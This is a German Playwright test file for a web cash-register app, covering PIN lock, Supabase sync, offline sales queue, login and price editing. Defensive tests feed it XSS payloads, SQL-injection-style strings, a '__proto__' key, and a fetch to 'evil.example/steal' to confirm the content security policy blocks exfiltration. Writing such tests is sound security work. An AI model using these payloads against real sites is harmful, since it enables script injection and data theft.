"""
Browser-Tests der Kasse (Playwright, Chromium, Handy- und Tablet-Größe).
Ausführen:  pytest tests/e2e
"""
import json

import pytest
from playwright.sync_api import expect

from conftest import PIN, SB, collect_coverage, enter_pin, login, open_kasse, start_coverage, tap

XSS = '<img src=x onerror="window.__xss=1">'
XSS2 = "<script>window.__xss=2</script>"


@pytest.fixture(params=[{"width": 390, "height": 844}, {"width": 1180, "height": 820}], ids=["handy", "tablet"])
def page(browser, request):
    ctx = browser.new_context(viewport=request.param, has_touch=True, locale="de-DE", service_workers="block")
    p = ctx.new_page()
    cdp = start_coverage(ctx, p)
    yield p
    collect_coverage(cdp)
    assert not getattr(p, "errors", []), f"JavaScript-Fehler: {p.errors}"
    assert not getattr(p, "foreign", []), f"Anfrage an fremden Host: {p.foreign}"
    ctx.close()


def total(page):
    return page.inner_text("#total").replace("\xa0", " ")


def outbox(page):
    return page.evaluate("JSON.parse(localStorage.getItem('jfw-kasse:outbox') || '[]')")


def wait_sent(page, timeout_ms=5000):
    """Wartet, bis die Warteschlange leer ist (ohne wait_for_function – die CSP verbietet eval)."""
    for _ in range(timeout_ms // 50):
        if not outbox(page):
            return
        page.wait_for_timeout(50)
    raise AssertionError(f"Warteschlange nicht leer: {outbox(page)}")


# ---------------------------------------------------------------- Grundfunktion

def test_falsche_pin_wird_abgelehnt(page, base_url):
    open_kasse(page, base_url, unlock=False)
    enter_pin(page, "123456")
    page.wait_for_timeout(200)
    expect(page.locator("#lock")).to_be_visible()
    expect(page.locator("#app")).to_be_hidden()
    enter_pin(page, PIN)
    expect(page.locator("#app")).to_be_visible()


def test_ohne_supabase_keine_netzanfragen(page, base_url):
    reqs = []
    page.on("request", lambda r: reqs.append(r.url))
    open_kasse(page, base_url)
    expect(page.locator("#syncBtn")).to_be_hidden()
    tap(page, "gluehwein-rot", 2)
    tap(page, "__return")
    assert total(page) == "6,00 €"          # 2×2,50 + 2×1 Pfand − 1
    page.click("#done")
    assert outbox(page) == []
    assert not [u for u in reqs if "supabase" in u]


def test_rueckgeld_und_pfand(page, base_url):
    open_kasse(page, base_url)
    tap(page, "brettchen")
    assert total(page) == "31,00 €"
    page.click('[data-cash="5000"]')
    assert page.inner_text("#change").replace("\xa0", " ") == "19,00 €"


# ---------------------------------------------------------------- Preisliste aus Supabase

def test_preisliste_aus_supabase_und_offline_cache(page, base_url, sb):
    open_kasse(page, base_url, sb)
    expect(page.locator('[data-id="gluehwein-rot"] .price')).to_have_text("3,00\xa0€")
    expect(page.locator('[data-id="augustiner-hell"]')).to_have_count(0)   # nicht in Supabase
    # Neu laden ohne Internet → Liste kommt aus dem lokalen Speicher
    sb.offline = True
    page.reload()   # Entsperrung gilt pro Browser-Sitzung weiter
    expect(page.locator('[data-id="gluehwein-rot"] .price')).to_have_text("3,00\xa0€")


def test_xss_in_preisliste_wird_als_text_angezeigt(page, base_url, sb):
    sb.rows = [
        {"id": "boese", "category": XSS2, "name": XSS, "note": XSS2, "price_cents": 100, "pfand": 0, "sort": 1},
    ]
    open_kasse(page, base_url, sb)
    expect(page.locator('[data-id="boese"] .name')).to_have_text(XSS)
    tap(page, "boese")
    page.wait_for_timeout(300)
    assert page.evaluate("window.__xss") is None
    assert page.locator("#menu img, #menu script, #cartLines img").count() == 0


def test_manipulierte_preisliste_wird_gefiltert(page, base_url, sb):
    sb.rows = [
        {"id": "ok", "category": "A", "name": "Gut", "note": None, "price_cents": 250, "pfand": 1, "sort": 1},
        {"id": "neg", "category": "A", "name": "Negativ", "note": None, "price_cents": -500, "pfand": 0, "sort": 2},
        {"id": "x\" onclick=\"alert(1)", "category": "A", "name": "Böse ID", "note": None, "price_cents": 1, "pfand": 0, "sort": 3},
        {"id": "pf", "category": "A", "name": "Pfand kaputt", "note": None, "price_cents": 100, "pfand": 1.5, "sort": 4},
        {"id": "teuer", "category": "A", "name": "Zu teuer", "note": None, "price_cents": 10**9, "pfand": 0, "sort": 5},
    ]
    open_kasse(page, base_url, sb)
    expect(page.locator('[data-id="ok"]')).to_have_count(1)
    for bad in ["neg", "pf", "teuer"]:
        expect(page.locator(f'[data-id="{bad}"]')).to_have_count(0)
    assert page.locator(".tile").count() == 2   # "ok" + Rückgabe


def test_komplett_kaputte_preisliste_faellt_auf_items_js_zurueck(page, base_url, sb):
    sb.rows = [{"nonsense": True}]
    open_kasse(page, base_url, sb)
    expect(page.locator('[data-id="augustiner-hell"]')).to_have_count(1)


# ---------------------------------------------------------------- Login & Senden

def test_falsches_passwort(page, base_url, sb):
    open_kasse(page, base_url, sb)
    login(page, password="falsch")
    expect(page.locator("#syncError")).to_have_text("E-Mail oder Passwort falsch")
    assert page.evaluate("localStorage.getItem('jfw-kasse:sb-session')") is None


def test_login_und_verkauf_wird_gesendet(page, base_url, sb):
    open_kasse(page, base_url, sb)
    login(page)
    expect(page.locator("#syncDialog")).not_to_be_visible()
    # Passwort darf nirgends gespeichert sein
    storage = page.evaluate("JSON.stringify(localStorage)")
    assert "richtig" not in storage

    tap(page, "gluehwein-rot", 2)
    tap(page, "brettchen")
    tap(page, "__return", 2)
    page.click("#done")
    wait_sent(page)

    assert len(sb.sales) == 1
    sale = next(iter(sb.sales.values()))
    assert sale["items"] == [
        {"item_id": "gluehwein-rot", "name": "Roter Glühwein", "qty": 2, "price_cents": 300},
        {"item_id": "brettchen", "name": "Brettchen (11er)", "qty": 1, "price_cents": 2000},
    ]
    assert sale["pfand_count"] == 13
    assert sale["returns_count"] == 2
    assert sale["total_cents"] == 600 + 2000 + 1300 - 200
    # Uhrzeit ist dabei
    assert sale["sold_at"].endswith("Z")
    post = [r for r in sb.requests if r[1].startswith("/rest/v1/sales")][0]
    assert post[2]["authorization"].startswith("Bearer access-")
    expect(page.locator("#syncBtn")).to_have_attribute("data-state", "ok")


def test_offline_weiterverkaufen_und_spaeter_senden(page, base_url, sb):
    open_kasse(page, base_url, sb)
    login(page)
    page.wait_for_timeout(200)
    sb.offline = True
    for _ in range(3):
        tap(page, "kinderpunsch")
        page.click("#done")
    # Kasse blockiert nicht, Verkäufe warten lokal
    assert len(outbox(page)) == 3
    expect(page.locator("#syncCount")).to_have_text("3")
    assert sb.sales == {}

    sb.offline = False
    page.evaluate("window.dispatchEvent(new Event('online'))")
    wait_sent(page)
    assert len(sb.sales) == 3
    expect(page.locator("#syncCount")).to_have_text("")


def test_verlorene_antwort_fuehrt_nicht_zu_doppelten_verkaeufen(page, base_url, sb):
    open_kasse(page, base_url, sb)
    login(page)
    page.wait_for_timeout(200)
    sb.store_then_fail = True          # Server speichert, Antwort geht verloren
    tap(page, "kinderpunsch")
    page.click("#done")
    page.wait_for_timeout(300)
    assert len(outbox(page)) == 1      # Kasse denkt: nicht gesendet
    page.evaluate("window.KasseSync.flush()")
    wait_sent(page)
    sales_posts = [r for r in sb.requests if r[1].startswith("/rest/v1/sales")]
    assert len(sales_posts) == 2       # zweimal gesendet …
    assert len(sb.sales) == 1          # … aber nur einmal gespeichert


def test_abgelaufenes_token_wird_erneuert(page, base_url, sb):
    open_kasse(page, base_url, sb)
    login(page)
    page.wait_for_timeout(200)
    sb.unauthorized_once = True
    tap(page, "kinderpunsch")
    page.click("#done")
    wait_sent(page)
    assert len(sb.sales) == 1
    assert any("grant_type=refresh_token" in r[1] for r in sb.requests)


def test_serverfehler_behaelt_verkauf(page, base_url, sb):
    open_kasse(page, base_url, sb)
    login(page)
    page.wait_for_timeout(200)
    sb.fail_sales_status = 500
    tap(page, "kinderpunsch")
    page.click("#done")
    page.wait_for_timeout(300)
    assert len(outbox(page)) == 1
    expect(page.locator("#syncBtn")).to_have_attribute("data-state", "err")


# ---------------------------------------------------------------- Manipulation lokaler Daten

def test_manipulierte_warteschlange_wird_nicht_gesendet(page, base_url, sb):
    evil = [
        {"id": "1; drop table sales", "sold_at": "x", "device": "x", "items": [], "pfand_count": 0,
         "returns_count": 1, "pfand_cents": 100, "total_cents": -100},
        {"id": "11111111-1111-4111-8111-111111111111", "sold_at": "2026-12-12T10:00:00.000Z", "device": "x",
         "items": [{"item_id": "a", "name": "a", "qty": 1, "price_cents": 1}], "pfand_count": 0,
         "returns_count": 0, "pfand_cents": 100, "total_cents": 1, "user_id": "fremd"},
        "kaputt", None, 42,
    ]
    init = f"localStorage.setItem('jfw-kasse:outbox', {json.dumps(json.dumps(evil))});"
    open_kasse(page, base_url, sb, before=init)
    login(page)
    tap(page, "kinderpunsch")
    page.click("#done")
    wait_sent(page)
    assert len(sb.sales) == 1
    assert next(iter(sb.sales.values()))["items"][0]["item_id"] == "kinderpunsch"


def test_manipulierte_lokale_preise_werden_ignoriert(page, base_url):
    init = """localStorage.setItem('jfw-kasse:prices:v1', JSON.stringify({
        'gluehwein-rot': -500, 'kinderpunsch': '0', 'brettchen': 1.5, '__proto__': 1,
        '<img src=x onerror=window.__xss=1>': 1 }));"""
    open_kasse(page, base_url, before=init)
    tap(page, "gluehwein-rot")
    tap(page, "kinderpunsch")
    assert total(page) == "6,50 €"     # 2,50 + 2,00 + 2×1 Pfand → Originalpreise
    expect(page.locator("#overrideBanner")).to_be_hidden()
    assert page.evaluate("window.__xss") is None


def test_manipulierter_menue_cache_wird_ignoriert(page, base_url, sb):
    sb.offline = True
    cache = {"menu": [{"category": XSS, "items": [{"id": "../../x", "name": XSS, "price": -1}]}],
             "pfandCents": -5, "fetchedAt": 1}
    init = f"localStorage.setItem('jfw-kasse:menu-cache', {json.dumps(json.dumps(cache))});"
    open_kasse(page, base_url, sb, before=init)
    expect(page.locator('[data-id="augustiner-hell"]')).to_have_count(1)   # Fallback items.js
    assert page.evaluate("window.__xss") is None


# ---------------------------------------------------------------- Eingaben

@pytest.mark.parametrize("eingabe,im_feld", [
    ("1; drop table sales", "1"), ("<script>", ""), ("-2", "2"), ("1e3", "13"), ("1 2", "12"),
])
def test_preis_eingabe_filtert_beim_tippen(page, base_url, eingabe, im_feld):
    open_kasse(page, base_url)
    page.click("#editToggle")
    page.click('[data-id="gluehwein-rot"]')
    page.fill("#priceInput", eingabe)
    assert page.input_value("#priceInput") == im_feld


@pytest.mark.parametrize("eingabe", ["", "9999", "1000,01", ","])
def test_preis_eingabe_lehnt_ungueltiges_ab(page, base_url, eingabe):
    open_kasse(page, base_url)
    page.click("#editToggle")
    page.click('[data-id="gluehwein-rot"]')
    page.fill("#priceInput", eingabe)
    page.click('#priceForm button[value="save"]')
    expect(page.locator("#priceError")).to_be_visible()
    page.click('#priceForm button[value="cancel"]')
    expect(page.locator('[data-id="gluehwein-rot"] .price')).to_have_text("2,50\xa0€")


def test_preis_aendern_funktioniert(page, base_url):
    open_kasse(page, base_url)
    page.click("#editToggle")
    page.click('[data-id="gluehwein-rot"]')
    page.fill("#priceInput", "3,20")
    page.click('#priceForm button[value="save"]')
    expect(page.locator('[data-id="gluehwein-rot"] .price')).to_have_text("3,20\xa0€")


def test_geraetename_mit_html_und_zu_lang(page, base_url, sb):
    open_kasse(page, base_url, sb)
    login(page)
    page.click("#syncBtn")
    page.fill("#deviceName", XSS)
    page.click('#syncForm button[value="close"]')
    tap(page, "kinderpunsch")
    page.click("#done")
    wait_sent(page)
    assert next(iter(sb.sales.values()))["device"] == XSS     # als Text gespeichert
    assert page.evaluate("window.__xss") is None

    page.click("#syncBtn")
    page.evaluate("document.querySelector('#deviceName').removeAttribute('maxlength')")
    page.fill("#deviceName", "x" * 41)
    page.click('#syncForm button[value="close"]')
    expect(page.locator("#syncError")).to_have_text("Gerätename: 1–40 Zeichen")


# ---------------------------------------------------------------- Browser-Schutz

def test_csp_blockiert_fremde_server_und_inline_skripte(page, base_url):
    open_kasse(page, base_url)
    page.foreign.clear()
    blocked = page.evaluate("""async () => {
        try { await fetch('https://evil.example/steal'); return false; } catch { return true; }
    }""")
    assert blocked
    page.evaluate("""() => {
        const s = document.createElement('script');
        s.textContent = 'window.__inline = 1';
        document.body.append(s);
    }""")
    assert page.evaluate("window.__inline") is None
    page.foreign.clear()   # CSP hat geblockt, bevor es rausging


# ---------------------------------------------------------------- weitere Bedienwege

def test_warenkorb_plus_minus_und_sperren(page, base_url):
    open_kasse(page, base_url)
    tap(page, "gluehwein-rot")
    page.click('#cartLines button[data-act="inc"][data-id="gluehwein-rot"]')
    assert total(page) == "7,00 €"
    page.click('#cartLines button[data-act="dec"][data-id="gluehwein-rot"]')
    page.click('#cartLines button[data-act="dec"][data-id="gluehwein-rot"]')
    expect(page.locator("#cartLines .empty")).to_be_visible()
    tap(page, "kinderpunsch")
    page.click("#lockBtn")
    expect(page.locator("#lock")).to_be_visible()
    page.reload()                                   # Sperre bleibt nach Neuladen
    expect(page.locator("#lock")).to_be_visible()
    page.keyboard.type(PIN)                         # Tastatur-Eingabe
    page.keyboard.press("Enter")
    expect(page.locator("#app")).to_be_visible()
    expect(page.locator("#cartLines .empty")).to_be_visible()


def test_pin_tastatur_korrektur(page, base_url):
    open_kasse(page, base_url, unlock=False)
    page.keyboard.type("99")
    page.keyboard.press("Backspace")
    page.keyboard.press("Escape")
    expect(page.locator("#pinDots span")).to_have_count(0)


def test_preise_zuruecksetzen_und_pfand_aendern(page, base_url):
    open_kasse(page, base_url)
    page.click("#editToggle")
    page.click('[data-id="__return"]')
    page.fill("#priceInput", "2")
    page.click('#priceForm button[value="save"]')
    page.click('[data-id="gluehwein-rot"]')
    page.fill("#priceInput", "9")
    page.click('#priceForm button[value="save"]')
    page.click('[data-id="gluehwein-rot"]')
    page.click('#priceForm button[value="reset"]')
    expect(page.locator('[data-id="gluehwein-rot"] .price')).to_have_text("2,50\xa0€")
    page.click("#editToggle")
    tap(page, "kinderpunsch")
    assert total(page) == "4,00 €"                  # 2,00 + 2,00 Pfand
    page.once("dialog", lambda d: d.accept())
    page.click("#resetPrices")
    expect(page.locator("#overrideBanner")).to_be_hidden()
    assert total(page) == "3,00 €"


def test_dark_mode_umschalten_bleibt_gespeichert(page, base_url):
    open_kasse(page, base_url)
    before = page.evaluate("document.documentElement.dataset.theme")
    page.click("#themeToggle")
    after = page.evaluate("document.documentElement.dataset.theme")
    assert before != after
    page.reload()
    assert page.evaluate("document.documentElement.dataset.theme") == after


def test_mobile_leiste_springt_zur_kasse(page, base_url):
    open_kasse(page, base_url)
    if page.viewport_size["width"] > 820:
        pytest.skip("nur auf dem Handy sichtbar")
    tap(page, "brettchen")
    page.click("#mobileBar")
    page.wait_for_timeout(600)
    top = page.evaluate("document.querySelector('#cart').getBoundingClientRect().top")
    assert 0 <= top < page.viewport_size["height"] / 2, top   # Kasse ist jetzt im Bild


def test_abmelden_mit_offenen_verkaeufen_fragt_nach(page, base_url, sb):
    open_kasse(page, base_url, sb)
    login(page)
    page.wait_for_timeout(200)
    sb.offline = True
    tap(page, "kinderpunsch")
    page.click("#done")
    page.click("#syncBtn")
    page.once("dialog", lambda d: d.dismiss())          # "Nein, nicht abmelden"
    page.click("#logoutBtn")
    expect(page.locator("#syncUser")).to_have_text("kasse@test.de")
    page.once("dialog", lambda d: d.accept())
    page.click("#logoutBtn")
    assert page.evaluate("localStorage.getItem('jfw-kasse:sb-session')") is None
    assert len(outbox(page)) == 1                       # Verkauf bleibt erhalten
    expect(page.locator("#syncBtn")).to_have_attribute("data-state", "warn")


def test_jetzt_senden_knopf(page, base_url, sb):
    open_kasse(page, base_url, sb)
    login(page)
    page.wait_for_timeout(200)
    sb.fail_sales_status = 500
    tap(page, "kinderpunsch")
    page.click("#done")
    page.wait_for_timeout(200)
    sb.fail_sales_status = None
    page.click("#syncBtn")
    page.click("#syncNowBtn")
    wait_sent(page)
    expect(page.locator("#syncError")).to_be_hidden()
    assert len(sb.sales) == 1


def test_login_ohne_eingaben_und_server_weg(page, base_url, sb):
    open_kasse(page, base_url, sb)
    page.click("#syncBtn")
    page.click("#loginBtn")
    expect(page.locator("#syncError")).to_have_text("Bitte gültige E-Mail eingeben")
    page.fill("#loginEmail", "kasse@test.de")
    page.click("#loginBtn")
    expect(page.locator("#syncError")).to_have_text("E-Mail und Passwort eingeben")
    sb.offline = True
    page.fill("#loginEmail", "kasse@test.de")
    page.fill("#loginPassword", "richtig")
    page.click("#loginBtn")
    expect(page.locator("#syncError")).to_have_text("Server nicht erreichbar")


def test_abgelaufene_anmeldung_wird_erkannt(page, base_url, sb):
    # Refresh-Token ungültig → Gerät wird abgemeldet, Verkauf bleibt lokal
    expired = json.dumps({"access_token": "alt", "refresh_token": "alt", "expires_at": 1, "email": "kasse@test.de"})
    init = f"localStorage.setItem('jfw-kasse:sb-session', {json.dumps(expired)});"
    open_kasse(page, base_url, sb, before=init)
    original = sb.handle

    def deny_refresh(route):
        if "grant_type=refresh_token" in route.request.url:
            return route.fulfill(status=400, headers=sb._cors(), content_type="application/json", body="{}")
        return original(route)
    page.unroute(f"{SB}/**")
    page.route(f"{SB}/**", deny_refresh)
    tap(page, "kinderpunsch")
    page.click("#done")
    page.wait_for_timeout(400)
    assert len(outbox(page)) == 1
    assert page.evaluate("localStorage.getItem('jfw-kasse:sb-session')") is None
    page.click("#syncBtn")
    expect(page.locator("#syncError")).to_have_text("Anmeldung abgelaufen – bitte neu anmelden")



# ---------------------------------------------------------------- Login mit Benutzername

def test_login_mit_benutzername(page, base_url, sb):
    open_kasse(page, base_url, sb, domain="test.de")
    page.click("#syncBtn")
    expect(page.locator("#loginEmailLabel")).to_have_text("Benutzername")
    page.type("#loginEmail", "Kasse <b>!")              # Großbuchstaben/Sonderzeichen werden gefiltert
    assert page.input_value("#loginEmail") == "kasseb"
    page.fill("#loginEmail", "kasse")
    page.fill("#loginPassword", "richtig")
    page.click("#loginBtn")
    expect(page.locator("#syncDialog")).not_to_be_visible()
    assert sb.login_emails[-1] == "kasse@test.de"
    page.click("#syncBtn")
    expect(page.locator("#syncUser")).to_have_text("kasse")


def test_benutzername_kann_domain_nicht_umgehen(page, base_url, sb):
    open_kasse(page, base_url, sb, domain="test.de")
    page.click("#syncBtn")
    page.evaluate("document.querySelector('#loginEmail').value = 'chef@andere-domain.de'")  # am Filter vorbei
    page.fill("#loginPassword", "richtig")
    page.click("#loginBtn")
    expect(page.locator("#syncError")).to_have_text("Benutzername: nur a–z, 0–9, . - _")
    assert "chef@andere-domain.de" not in sb.login_emails


def test_ohne_domain_braucht_es_eine_email(page, base_url, sb):
    open_kasse(page, base_url, sb)
    login(page, user="kasse")
    expect(page.locator("#syncError")).to_have_text("Bitte gültige E-Mail eingeben")
    assert sb.login_emails == []


# ---------------------------------------------------------------- Gegebenen Betrag eintippen

def change(page):
    return page.inner_text("#change").replace("\xa0", " ")


def test_gegeben_direkt_eingeben(page, base_url):
    open_kasse(page, base_url)
    tap(page, "brettchen")                       # 31,00 €
    page.fill("#givenInput", "50")
    assert change(page) == "19,00 €"
    page.fill("#givenInput", "31,5")
    assert change(page) == "0,50 €"
    page.fill("#givenInput", "20")
    expect(page.locator("#changeLabel")).to_have_text("Fehlt noch")
    assert change(page) == "11,00 €"


@pytest.mark.parametrize("tippen,im_feld", [
    ("abc20,5x", "20,5"), ("-10", "10"), ("1.5", "1,5"), ("12345", "1234"), ("<b>7</b>", "7"), ("5,,99", "5,99"),
])
def test_gegeben_feld_nimmt_nur_zahlen(page, base_url, tippen, im_feld):
    open_kasse(page, base_url)
    tap(page, "kinderpunsch")
    page.fill("#givenInput", "")
    page.type("#givenInput", tippen)
    assert page.input_value("#givenInput") == im_feld


def test_gegeben_eingabe_und_schnelltasten_kombiniert(page, base_url):
    open_kasse(page, base_url)
    tap(page, "gluehwein-rot", 2)                # 7,00 €
    page.fill("#givenInput", "2")
    page.click('[data-cash="500"]')              # +5 €
    assert page.input_value("#givenInput") == "7,00"
    expect(page.locator("#changeLabel")).to_have_text("Rückgeld")
    assert change(page) == "0,00 €"
    page.click('[data-cash="clear"]')
    assert page.input_value("#givenInput") == ""
    page.click('[data-cash="exact"]')
    assert page.input_value("#givenInput") == "7,00"
    page.click("#done")                           # nächster Kunde → leer
    tap(page, "kinderpunsch")
    assert page.input_value("#givenInput") == ""


def test_gegeben_enter_formatiert(page, base_url):
    open_kasse(page, base_url)
    tap(page, "kinderpunsch")
    page.fill("#givenInput", "10,5")
    page.press("#givenInput", "Enter")
    assert page.input_value("#givenInput") == "10,50"
    assert change(page) == "7,50 €"



# ---------------------------------------------------------------- Automatische Anmeldung

def test_auto_login_nach_pin(page, base_url, sb):
    sb.password = PIN                       # Supabase-Passwort von kasse = Kassen-Passwort
    open_kasse(page, base_url, sb, domain="test.de")
    page.wait_for_timeout(400)
    assert sb.login_emails == ["kasse@test.de"]
    expect(page.locator("#syncBtn")).to_have_attribute("data-state", "ok")
    expect(page.locator("#syncDialog")).not_to_be_visible()
    expect(page.locator("#reportTab")).to_be_hidden()            # kasse sieht keinen Reiter
    tap(page, "kinderpunsch")
    page.click("#done")
    wait_sent(page)
    assert len(sb.sales) == 1
    # PIN steht nirgends im Speicher
    assert PIN not in page.evaluate("JSON.stringify(localStorage) + JSON.stringify(sessionStorage)")


def test_auto_login_falsches_passwort(page, base_url, sb):
    open_kasse(page, base_url, sb, domain="test.de")             # sb.password ist ein anderes
    page.wait_for_timeout(400)
    assert sb.login_emails == ["kasse@test.de"]
    expect(page.locator("#syncBtn")).to_have_attribute("data-state", "err")
    page.click("#syncBtn")
    expect(page.locator("#syncState")).to_contain_text("Automatische Anmeldung fehlgeschlagen")
    page.evaluate("window.dispatchEvent(new Event('online'))")
    page.wait_for_timeout(300)
    assert len(sb.login_emails) == 1, "falsches Passwort darf nicht dauernd wiederholt werden"


def test_auto_login_offline_dann_online(page, base_url, sb):
    sb.password = PIN
    sb.offline = True
    open_kasse(page, base_url, sb, domain="test.de")
    tap(page, "kinderpunsch")
    page.click("#done")                                         # Verkauf wartet lokal
    sb.offline = False
    page.evaluate("window.dispatchEvent(new Event('online'))")
    wait_sent(page)
    assert sb.login_emails[-1] == "kasse@test.de"
    assert len(sb.sales) == 1


def test_kein_auto_login_ohne_domain(page, base_url, sb):
    sb.password = PIN
    open_kasse(page, base_url, sb)                              # kasseUser "kasse", aber keine Domain
    page.wait_for_timeout(300)
    assert sb.login_emails == []
    expect(page.locator("#syncBtn")).to_have_attribute("data-state", "warn")


def test_auto_login_nicht_wenn_schon_angemeldet(page, base_url, sb):
    sb.password = "richtig"
    open_kasse(page, base_url, sb, domain="test.de")
    page.wait_for_timeout(300)
    login(page, user="admin", password="admin-pw")
    page.wait_for_timeout(300)
    n = len(sb.login_emails)
    page.click("#lockBtn")
    enter_pin(page, PIN)
    page.wait_for_timeout(300)
    assert len(sb.login_emails) == n, "Admin-Anmeldung darf nicht durch kasse ersetzt werden"


# ---------------------------------------------------------------- Reiter Auswertung

def test_admin_hat_reiter_zur_auswertung(page, base_url, sb):
    open_kasse(page, base_url, sb, domain="test.de")
    expect(page.locator("#reportTab")).to_be_hidden()
    login(page, user="admin", password="admin-pw")
    expect(page.locator("#reportTab")).to_be_visible()
    # Auswertung öffnet sich ohne zweite Anmeldung
    page.route("**/auswertung/index.html", lambda r: r.fulfill(
        content_type="text/html", body=_report_html()))
    page.click("#reportTab")
    expect(page.locator("#reportView")).to_be_visible()
    expect(page.locator("#results")).to_be_visible()
    expect(page.locator("#subtitle")).to_have_text("admin")
    assert sb.login_emails.count("admin@test.de") == 1


def test_kasse_hat_keinen_reiter(page, base_url, sb):
    open_kasse(page, base_url, sb)
    login(page)
    page.wait_for_timeout(300)
    expect(page.locator("#reportTab")).to_be_hidden()


def _report_html():
    from conftest import _index_html
    return _index_html(True, "auswertung/index.html")


def test_abhaken_nur_mit_schalter(page, base_url):
    open_kasse(page, base_url)
    tap(page, "gluehwein-rot", 2)
    tap(page, "kinderpunsch")
    # Aus: keine Haken, Name ist kein Knopf
    expect(page.locator("#cartLines [data-check]")).to_have_count(0)
    expect(page.locator("#cartLines .check-hint")).to_have_count(0)

    page.click("#checkToggle")
    expect(page.locator("#checkToggle")).to_have_attribute("aria-pressed", "true")
    expect(page.locator("#cartLines .check-hint")).to_contain_text("Noch offen: 3")
    rot = page.locator('#cartLines [data-check="gluehwein-rot"]')
    rot.click()
    expect(rot).to_contain_text("1/2 fertig")
    expect(page.locator("#cartLines .check-hint")).to_contain_text("Noch offen: 2")
    rot.click()
    expect(page.locator("#cartLines li.done")).to_have_count(1)
    page.click('#cartLines [data-check="kinderpunsch"]')
    expect(page.locator("#cartLines .check-hint")).to_have_text("Alles fertig ✓")
    rot.click()                                       # nach "fertig" wieder auf 0
    expect(page.locator("#cartLines li.done")).to_have_count(1)
    rot.click(); rot.click()
    # Menge verringern kürzt "fertig" mit
    page.click('#cartLines button[data-act="dec"][data-id="gluehwein-rot"]')
    expect(rot).to_contain_text("fertig")
    expect(page.locator("#cartLines li.done")).to_have_count(2)
    assert total(page) == "6,50 €"                   # Preise unverändert

    # Schalter bleibt nach Neuladen an, Haken sind beim neuen Verkauf weg
    page.click("#done")
    page.reload()
    expect(page.locator("#checkToggle")).to_have_attribute("aria-pressed", "true")
    tap(page, "kinderpunsch")
    expect(page.locator("#cartLines li.done")).to_have_count(0)

    page.click("#checkToggle")
    expect(page.locator("#cartLines [data-check]")).to_have_count(0)
